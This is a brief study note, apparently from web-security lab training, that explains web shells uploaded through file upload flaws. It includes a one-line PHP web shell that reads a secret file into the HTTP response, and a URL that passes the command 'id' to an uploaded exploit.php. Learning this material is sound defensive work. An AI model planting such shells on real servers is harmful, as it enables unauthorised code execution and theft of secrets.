---
tags:
  - web
  - file-upload
  - web-shell
  - rce
---
# File Upload - Web Shells Basics

A **web shell** is a malicious script uploaded to a web server endpoint that lets you execute code or read files over normal HTTP traffic. Because it uses standard HTTP requests, basic firewalls typically do not block it—when you visit the uploaded `.php` file, Apache passes it to the PHP interpreter and returns the output.

## Examples
```text
/example/exploit.php?command=id
```

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```
- `file_get_contents()` reads the target file from the server's filesystem.
- `echo` prints its contents into the HTTP response.

## Related
- [[File Upload Vulnerabilities]]
- [[OS Command Injection - Basics]]